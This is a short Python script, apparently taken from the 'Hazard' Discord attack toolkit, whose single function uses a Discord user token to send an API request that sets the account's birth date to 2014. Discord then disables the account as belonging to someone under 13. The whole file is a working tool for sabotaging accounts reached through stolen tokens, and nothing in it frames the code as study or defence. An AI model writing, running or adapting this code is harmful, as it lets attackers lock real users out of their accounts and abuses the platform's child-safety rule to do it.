# Hazard Token Disable - Simplified for API usage
import requests
from util.plugins.common import getheaders

def TokenDisable(token):
    """Disable Discord token by setting age below 13"""
    try:
        res = requests.patch(
            'https://discordapp.com/api/v9/users/@me',
            headers=getheaders(token),
            json={'date_of_birth': '2014-2-11'}
        )
        
        if res.status_code == 400:
            res_message = res.json().get('date_of_birth', ['no response message'])[0]
            
            if res_message == "You need to be 13 or older in order to use Discord.":
                return {'success': True, 'message': 'Token successfully disabled'}
            elif res_message == "You cannot update your date of birth.":
                return {'success': False, 'error': 'Account cannot be disabled (DOB already set)'}
            else:
                return {'success': False, 'error': f'Unknown response: {res_message}'}
        else:
            return {'success': False, 'error': 'Failed to disable account'}
    except Exception as e:
        return {'success': False, 'error': str(e)}
